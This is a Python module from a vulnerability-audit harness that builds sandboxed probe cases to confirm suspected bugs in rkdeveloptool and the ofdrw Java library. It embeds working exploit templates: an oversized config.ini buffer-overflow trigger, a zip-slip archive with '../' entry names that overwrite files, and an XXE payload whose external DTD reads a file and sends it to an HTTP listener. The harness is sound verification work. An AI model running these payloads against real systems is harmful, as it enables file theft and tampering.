"""Probe preparation: locate local assets, generate trigger inputs and commands.

Probe never starts new containers or downloads anything.  It reuses local
build outputs, local jars and local images; when an asset is missing it emits
an explicit build plan and leaves the case unavailable (fail-closed).
"""

from __future__ import annotations

import shutil
import time
from pathlib import Path

from vulnagent.harness.images import DEFAULT_RESEARCH_IMAGE

from .models import AuditCandidate, ProbeBundle, ProbeCase, TargetDescriptor

_LONG = "A" * 600


def _find_upwards(start: Path, relative: str, levels: int = 5) -> Path | None:
    current = start.resolve()
    for _ in range(levels + 1):
        candidate = current / relative
        if candidate.exists():
            return candidate
        if current.parent == current:
            break
        current = current.parent
    return None


def _find_jars(start: Path) -> Path | None:
    current = start.resolve()
    for _ in range(6):
        candidate = current / "jars"
        if candidate.is_dir() and any(candidate.glob("*.jar")):
            return candidate
        if current.parent == current:
            break
        current = current.parent
    return None


def _find_file_upwards(start: Path, name: str, levels: int = 6) -> Path | None:
    current = start.resolve()
    for _ in range(levels + 1):
        candidate = current / name
        if candidate.is_file():
            return candidate
        if current.parent == current:
            break
        current = current.parent
    return None


def _write(path: Path, text: str) -> str:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return str(path)


def _docker_available() -> bool:
    return shutil.which("docker") is not None


# ---------------------------------------------------------------------------
# rkdeveloptool / firmware pack probes
# ---------------------------------------------------------------------------

_FIRMWARE_KIND_BY_LINE = {
    1026: "chip",
    1067: "code471",
    1072: "code471",
    1104: "code472",
    1109: "code472",
    1147: "loader_name",
    1150: "loader_name",
    1152: "loader_name",
    1158: "loader_pair",
    1164: "loader_pair",
    1180: "out_path",
    1249: "opts",
}


def _firmware_payload(kind: str, value: str) -> str:
    if kind == "chip":
        return f"[CHIP_NAME]\nNAME={value}\n"
    if kind == "code471":
        return f"[CODE471_OPTION]\nNUM=1\nPath2={value}\n"
    if kind == "code472":
        return f"[CODE472_OPTION]\nNUM=1\nPath2={value}\n"
    if kind == "loader_name":
        return f"[LOADER_OPTION]\nNUM=1\nLOADER5={value}\n"
    if kind == "loader_pair":
        return f"[LOADER_OPTION]\nNUM=1\nLOADER0=X\nX={value}\n"
    if kind == "out_path":
        return f"[OUTPUT]\nPATH={value}\n"
    return f"{value}\n"


def _firmware_control(kind: str) -> str:
    if kind == "chip":
        return "[CHIP_NAME]\nNAME=RK320A\n"
    if kind == "code471":
        return "[CODE471_OPTION]\nNUM=1\nPath1=ok.bin\n"
    if kind == "code472":
        return "[CODE472_OPTION]\nNUM=1\nPath1=ok.bin\n"
    if kind == "loader_name":
        return "[LOADER_OPTION]\nNUM=1\nLOADER0=X\n"
    if kind == "loader_pair":
        return "[LOADER_OPTION]\nNUM=1\nLOADER0=X\nX=ok.bin\n"
    if kind == "out_path":
        return "[OUTPUT]\nPATH=ok.bin\n"
    return "[CHIP_NAME]\nNAME=RK320A\n"


def _firmware_probe(
    repo_root: Path,
    candidates: list[AuditCandidate],
    case_root: Path,
) -> tuple[list[ProbeCase], list[dict[str, object]], list[str], list[str]]:
    cases: list[ProbeCase] = []
    skipped: list[dict[str, object]] = []
    notes: list[str] = []
    build_plan = [
        f"docker run --rm -v <firmware-root>:/work -w /work {DEFAULT_RESEARCH_IMAGE} harness/build_cli.sh",
        "The ASan CLI build is reused when build/rkdeveloptool already exists (no rebuild).",
    ]
    binary = _find_upwards(repo_root, "build/rkdeveloptool")
    if binary is None or not _docker_available():
        reason = "prebuilt ASan binary not found" if binary is None else "docker CLI not found"
        for candidate in candidates:
            skipped.append({"candidate": candidate.slug, "reason": reason})
        return cases, skipped, build_plan, notes

    firmware_root = binary.parent.parent
    notes.append(f"reusing prebuilt ASan binary: {binary}")
    groups: dict[str, list[AuditCandidate]] = {}
    for candidate in candidates:
        # Only main.cpp lines have a crafted config.ini template.  Anything
        # else must stay skipped instead of borrowing another probe's result.
        if not candidate.path.endswith("main.cpp") or candidate.line not in _FIRMWARE_KIND_BY_LINE:
            skipped.append(
                {"candidate": candidate.slug, "reason": "no trigger template for this file/line"}
            )
            continue
        kind = _FIRMWARE_KIND_BY_LINE[candidate.line]
        groups.setdefault(kind, []).append(candidate)
    for kind, group in sorted(groups.items()):
        case_id = f"firmware_{kind}"
        case_dir = case_root / case_id
        _write(case_dir / "payload" / "config.ini", _firmware_payload(kind, _LONG))
        _write(case_dir / "control" / "config.ini", _firmware_control(kind))
        run_command = [
            "docker",
            "run",
            "--rm",
            "--name",
            f"va-audit-{case_id}-{{run_id}}",
            "-e",
            "ASAN_OPTIONS=detect_leaks=0",
            # research-base:m1 defaults to kernel_supervisor.py as ENTRYPOINT.
            "--entrypoint",
            "sh",
            "-v",
            f"{firmware_root}:/src:ro",
            "-v",
            "{run_dir}:/work",
            "-w",
            "/work",
            DEFAULT_RESEARCH_IMAGE,
            "-c",
            "/src/build/rkdeveloptool pack",
        ]
        cases.append(
            ProbeCase(
                case_id=case_id,
                kind="native_cli",
                candidate_lines=sorted({item.line for item in group}),
                pattern="unbounded_buf_read",
                cwd=str(case_dir),
                run_command=run_command,
                signal="asan",
                files=[str(case_dir / "payload" / "config.ini"), str(case_dir / "control" / "config.ini")],
                notes=[
                    f"trigger kind={kind}; a 600-byte value exceeds char buf[256]",
                    "payload and control differ only in the crafted config.ini values",
                ],
            )
        )
    return cases, skipped, build_plan, notes


# ---------------------------------------------------------------------------
# ofdrw probes (Java)
# ---------------------------------------------------------------------------

_ZIP_SLIP_JAVA = """import org.ofdrw.reader.OFDReader;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class ZipSlipProbe {
    static void put(ZipOutputStream zos, String name, String content) throws IOException {
        ZipEntry e = new ZipEntry(name);
        zos.putNextEntry(e);
        zos.write(content.getBytes("UTF-8"));
        zos.closeEntry();
    }

    public static void main(String[] args) throws Exception {
        Path zip = Paths.get(args[0]).toAbsolutePath();
        Path sandbox = Paths.get(args[1]).toAbsolutePath();
        boolean control = args.length > 2 && "control".equals(args[2]);
        Path escaped = sandbox.resolve("tmp/escaped_in_tmp.txt");
        Path victim = sandbox.resolve("victim/overwrite_me.txt");

        Files.createDirectories(zip.getParent());
        Files.createDirectories(sandbox.resolve("tmp"));
        Files.createDirectories(victim.getParent());
        Files.writeString(victim, "ORIGINAL-DO-NOT-TOUCH");
        Files.deleteIfExists(escaped);

        try (ZipOutputStream zos = new ZipOutputStream(Files.newOutputStream(zip))) {
            put(zos, "OFD.xml",
                    "<ofd:OFD xmlns:ofd=\\"http://www.ofdspec.org/2016\\" DocType=\\"OFD\\" Version=\\"1.2\\">"
                            + "<ofd:DocBody><ofd:DocRoot>Doc_0/Document.xml</ofd:DocRoot></ofd:DocBody></ofd:OFD>");
            if (control) {
                put(zos, "Doc_0/Document.xml", "<Document/>");
            } else {
                put(zos, "../escaped_in_tmp.txt", "ZIPSLIP-ESCAPED");
                put(zos, "../../victim/overwrite_me.txt", "ZIPSLIP-OVERWRITE");
            }
        }

        OFDReader reader = null;
        try {
            reader = new OFDReader(zip);
            System.out.println("WORKDIR=" + reader.getWorkDir());
        } catch (Throwable t) {
            System.out.println("CTOR_EXCEPTION=" + t.getClass().getName() + ": " + t.getMessage());
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (Exception ignored) {
                }
            }
        }

        System.out.println("ESCAPED_PATH=" + escaped + " EXISTS=" + Files.exists(escaped));
        if (Files.exists(escaped)) {
            System.out.println("ESCAPED_CONTENT=" + Files.readString(escaped));
        }
        System.out.println("VICTIM_PATH=" + victim + " CONTENT=" + Files.readString(victim));
    }
}
"""

_XXE_JAVA = """import com.sun.net.httpserver.HttpServer;
import org.ofdrw.crypto.OFDDecryptor;
import org.ofdrw.crypto.OFDEncryptor;
import org.ofdrw.crypto.decryptor.UserPasswordDecryptor;
import org.ofdrw.crypto.enryptor.UserPasswordEncryptor;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;

public class DecryptXxeProbe {
    static final List<String> REQUESTS = new CopyOnWriteArrayList<>();

    private static Map<String, byte[]> readZip(Path zip) throws Exception {
        Map<String, byte[]> map = new LinkedHashMap<>();
        try (InputStream in = Files.newInputStream(zip);
             ZipInputStream zis = new ZipInputStream(in)) {
            ZipEntry e;
            while ((e = zis.getNextEntry()) != null) {
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                zis.transferTo(bos);
                map.put(e.getName(), bos.toByteArray());
            }
        }
        return map;
    }

    private static void writeZip(Path zip, Map<String, byte[]> map) throws Exception {
        try (OutputStream out = Files.newOutputStream(zip);
             ZipOutputStream zos = new ZipOutputStream(out)) {
            for (Map.Entry<String, byte[]> en : map.entrySet()) {
                zos.putNextEntry(new ZipEntry(en.getKey()));
                zos.write(en.getValue());
                zos.closeEntry();
            }
        }
    }

    public static void main(String[] args) throws Exception {
        Path src = Paths.get(args[0]);
        Path sandbox = Paths.get(args[1]).toAbsolutePath();
        boolean control = args.length > 2 && "control".equals(args[2]);
        Path secret = sandbox.resolve("xxe_secret.txt");
        String marker = "XXE_PWNED_MARKER";

        Files.createDirectories(sandbox);
        Files.writeString(secret, marker, StandardCharsets.UTF_8);

        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        int port = server.getAddress().getPort();
        server.createContext("/", exchange -> {
            String uri = exchange.getRequestURI().toString();
            REQUESTS.add(uri);
            byte[] body;
            String dtd = "<!ENTITY % file SYSTEM \\"" + secret.toUri() + "\\">\\n"
                    + "<!ENTITY % all \\"<!ENTITY &#37; send SYSTEM 'http://127.0.0.1:" + port + "/leak?%file;'>\\">\\n"
                    + "%all;\\n%send;\\n";
            if (uri.startsWith("/xxe.dtd")) {
                body = dtd.getBytes(StandardCharsets.UTF_8);
            } else {
                body = "ok".getBytes(StandardCharsets.UTF_8);
            }
            exchange.sendResponseHeaders(200, body.length);
            try (OutputStream os = exchange.getResponseBody()) {
                os.write(body);
            }
        });
        server.start();
        boolean leaked = false;
        // Guarantee the JVM always exits: the HTTP server keeps non-daemon
        // threads alive, so an exception in the middle of the probe would
        // otherwise hang the run until the outer timeout.
        try {

        Path enc1 = sandbox.resolve("enc1.ofd");
        Files.deleteIfExists(enc1);
        try (OFDEncryptor encryptor = new OFDEncryptor(src, enc1)) {
            encryptor.addUser(new UserPasswordEncryptor("tester", "test123456"));
            encryptor.encrypt();
        }
        Map<String, byte[]> entries = readZip(enc1);

        Path input = sandbox.resolve("input.ofd");
        if (control) {
            Files.copy(enc1, input);
        } else {
            String baseXml = "<?xml version=\\"1.0\\" encoding=\\"UTF-8\\"?>\\n"
                    + "<!DOCTYPE EncryptEntries [\\n"
                    + "<!ENTITY % remote SYSTEM \\"http://127.0.0.1:" + port + "/xxe.dtd\\">\\n"
                    + "%remote;\\n"
                    + "]>\\n"
                    + "<EncryptEntries ID=\\"1\\"/>";
            int len = baseXml.getBytes(StandardCharsets.UTF_8).length;
            int pad = (16 - (len % 16)) % 16;
            StringBuilder padding = new StringBuilder();
            for (int i = 0; i < pad; i++) {
                padding.append(' ');
            }
            String malicious = baseXml + padding;
            Map<String, byte[]> copy = new LinkedHashMap<>(entries);
            copy.put("entriesmap.dat", malicious.getBytes(StandardCharsets.UTF_8));
            writeZip(input, copy);
        }

        Path out = sandbox.resolve("decrypted_out.ofd");
        Path work = sandbox.resolve("decrypt_work");
        try (OFDDecryptor decryptor = new OFDDecryptor(input, out, work)) {
            decryptor.addUser(new UserPasswordDecryptor("test123456"));
            try {
                decryptor.decrypt();
                System.out.println("DECRYPT_OK=1");
            } catch (Throwable t) {
                System.out.println("DECRYPT_EXCEPTION=" + t.getClass().getName() + ": " + t.getMessage());
            }
        }

        Thread.sleep(800);
        } finally {
            server.stop(0);
            System.out.println("HTTP_REQUESTS=" + REQUESTS);
            leaked = REQUESTS.stream().anyMatch(r -> r.contains(marker));
            System.out.println("FILE_READ_CONFIRMED=" + leaked);
        }
    }
}
"""


def _java_classpath(jars: Path) -> str:
    return ";".join(str(path) for path in sorted(jars.glob("*.jar")))


def _ofdrw_probe(
    repo_root: Path,
    candidates: list[AuditCandidate],
    case_root: Path,
    subtype_kind: str,
) -> tuple[list[ProbeCase], list[dict[str, object]], list[str], list[str]]:
    cases: list[ProbeCase] = []
    skipped: list[dict[str, object]] = []
    notes: list[str] = []
    build_plan = [
        "mvn -pl ofdrw-reader,ofdrw-crypto -am -DskipTests package",
        "A local jars/ directory is reused when present (no Maven download).",
    ]
    jars = _find_jars(repo_root)
    if jars is None:
        for candidate in candidates:
            skipped.append({"candidate": candidate.slug, "reason": "local jars/ directory not found"})
        return cases, skipped, build_plan, notes
    classpath = _java_classpath(jars)
    notes.append(f"reusing local jars: {jars}")

    if subtype_kind == "zip":
        case_id = "ofdrw_zip_slip"
        case_dir = case_root / case_id
        _write(case_dir / "ZipSlipProbe.java", _ZIP_SLIP_JAVA)
        classes = case_dir / "classes"
        build = [
            "javac",
            "-encoding",
            "UTF-8",
            "-cp",
            classpath,
            "-d",
            str(classes),
            str(case_dir / "ZipSlipProbe.java"),
        ]
        run = [
            "java",
            "-Djava.io.tmpdir={run_dir}/sandbox/tmp",
            "-cp",
            f"{classes};{classpath}",
            "ZipSlipProbe",
            "{run_dir}/malicious.ofd",
            "{run_dir}/sandbox",
            "{mode}",
        ]
        cases.append(
            ProbeCase(
                case_id=case_id,
                kind="java_zip_slip",
                candidate_lines=sorted({item.line for item in candidates}),
                pattern="path_check_startsWith",
                cwd=str(case_dir),
                build_command=build,
                run_command=run,
                signal="zipslip",
                files=[str(case_dir / "ZipSlipProbe.java")],
                notes=["malicious OFD entry names escape the extraction directory"],
            )
        )
    elif subtype_kind == "xxe":
        source_ofd = _find_file_upwards(repo_root, "poc/xxe.ofd")
        if source_ofd is None:
            for candidate in candidates:
                skipped.append({"candidate": candidate.slug, "reason": "poc/xxe.ofd source not found"})
            return cases, skipped, build_plan, notes
        case_id = "ofdrw_xxe"
        case_dir = case_root / case_id
        _write(case_dir / "DecryptXxeProbe.java", _XXE_JAVA)
        (case_dir / "payload").mkdir(parents=True, exist_ok=True)
        shutil.copy2(source_ofd, case_dir / "payload" / "source.ofd")
        classes = case_dir / "classes"
        build = [
            "javac",
            "-encoding",
            "UTF-8",
            "-cp",
            classpath,
            "-d",
            str(classes),
            str(case_dir / "DecryptXxeProbe.java"),
        ]
        run = [
            "java",
            "-Djava.io.tmpdir={run_dir}/tmp",
            "-cp",
            f"{classes};{classpath}",
            "DecryptXxeProbe",
            "{run_dir}/source.ofd",
            "{run_dir}/sandbox",
            "{mode}",
        ]
        cases.append(
            ProbeCase(
                case_id=case_id,
                kind="java_xxe",
                candidate_lines=sorted({item.line for item in candidates}),
                pattern="xml_parser_unhardened",
                cwd=str(case_dir),
                build_command=build,
                run_command=run,
                signal="xxe",
                files=[str(case_dir / "DecryptXxeProbe.java"), str(source_ofd)],
                notes=["entriesmap.dat is replaced by plaintext XML that loads an external DTD"],
            )
        )
    return cases, skipped, build_plan, notes


# ---------------------------------------------------------------------------
# Public entry
# ---------------------------------------------------------------------------


def prepare_probes(
    target: TargetDescriptor,
    candidates: list[AuditCandidate],
    output_dir: str | Path,
) -> ProbeBundle:
    started = time.perf_counter()
    repo_root = Path(target.repo_root)
    case_root = Path(output_dir).resolve() / "cases"
    case_root.mkdir(parents=True, exist_ok=True)
    bundle = ProbeBundle(target=target.name, status="prepared")
    all_skipped: list[dict[str, object]] = []

    path_candidates = [item for item in candidates if item.pattern == "path_check_startsWith"]
    xml_candidates = [item for item in candidates if item.pattern == "xml_parser_unhardened"]
    buf_candidates = [item for item in candidates if item.pattern == "unbounded_buf_read"]
    other_candidates = [
        item
        for item in candidates
        if item.pattern == "partial_fix_marker"
    ]

    if path_candidates and "ZipUtil.java" in "\n".join(item.path for item in path_candidates):
        # The generated probe exercises ZipUtil#unzipStream only.  Every other
        # startsWith candidate must not inherit this result.
        zip_targets = [item for item in path_candidates if item.path.endswith("ZipUtil.java")]
        for candidate in path_candidates:
            if candidate not in zip_targets:
                all_skipped.append(
                    {"candidate": candidate.slug, "reason": "no executable probe template for this path check"}
                )
        cases, skipped, plan, notes = _ofdrw_probe(repo_root, zip_targets, case_root, "zip")
        bundle.cases.extend(cases)
        all_skipped.extend(skipped)
        bundle.build_plan.extend(plan)
        for case in cases:
            case.notes.extend(notes)
    elif path_candidates:
        for candidate in path_candidates:
            all_skipped.append(
                {"candidate": candidate.slug, "reason": "no executable probe template for this path check"}
            )

    if xml_candidates and "OFDDecryptor.java" in "\n".join(item.path for item in xml_candidates):
        xxe_targets = [item for item in xml_candidates if item.path.endswith("OFDDecryptor.java")]
        for candidate in xml_candidates:
            if candidate not in xxe_targets:
                all_skipped.append(
                    {"candidate": candidate.slug, "reason": "no executable probe template for this XML parser"}
                )
        cases, skipped, plan, notes = _ofdrw_probe(repo_root, xxe_targets, case_root, "xxe")
        bundle.cases.extend(cases)
        all_skipped.extend(skipped)
        bundle.build_plan.extend(plan)
        for case in cases:
            case.notes.extend(notes)
    elif xml_candidates:
        for candidate in xml_candidates:
            all_skipped.append(
                {"candidate": candidate.slug, "reason": "no executable probe template for this XML parser"}
            )

    if buf_candidates:
        cases, skipped, plan, notes = _firmware_probe(repo_root, buf_candidates, case_root)
        bundle.cases.extend(cases)
        all_skipped.extend(skipped)
        bundle.build_plan.extend(plan)
        for case in cases:
            case.notes.extend(notes)

    if other_candidates:
        case_id = "static_only"
        cases = [
            ProbeCase(
                case_id=case_id,
                kind="static",
                candidate_lines=sorted({item.line for item in other_candidates}),
                pattern="partial_fix_marker",
                cwd=str(case_root / case_id),
                signal="static",
                notes=["static-only recogniser; dynamic execution is not prepared"],
            )
        ]
        bundle.cases.extend(cases)

    bundle.skipped = all_skipped
    if not bundle.cases:
        bundle.status = "unavailable"
    elif all(case.kind == "static" for case in bundle.cases):
        bundle.status = "static_only"
    bundle.duration_s = round(time.perf_counter() - started, 3)
    return bundle
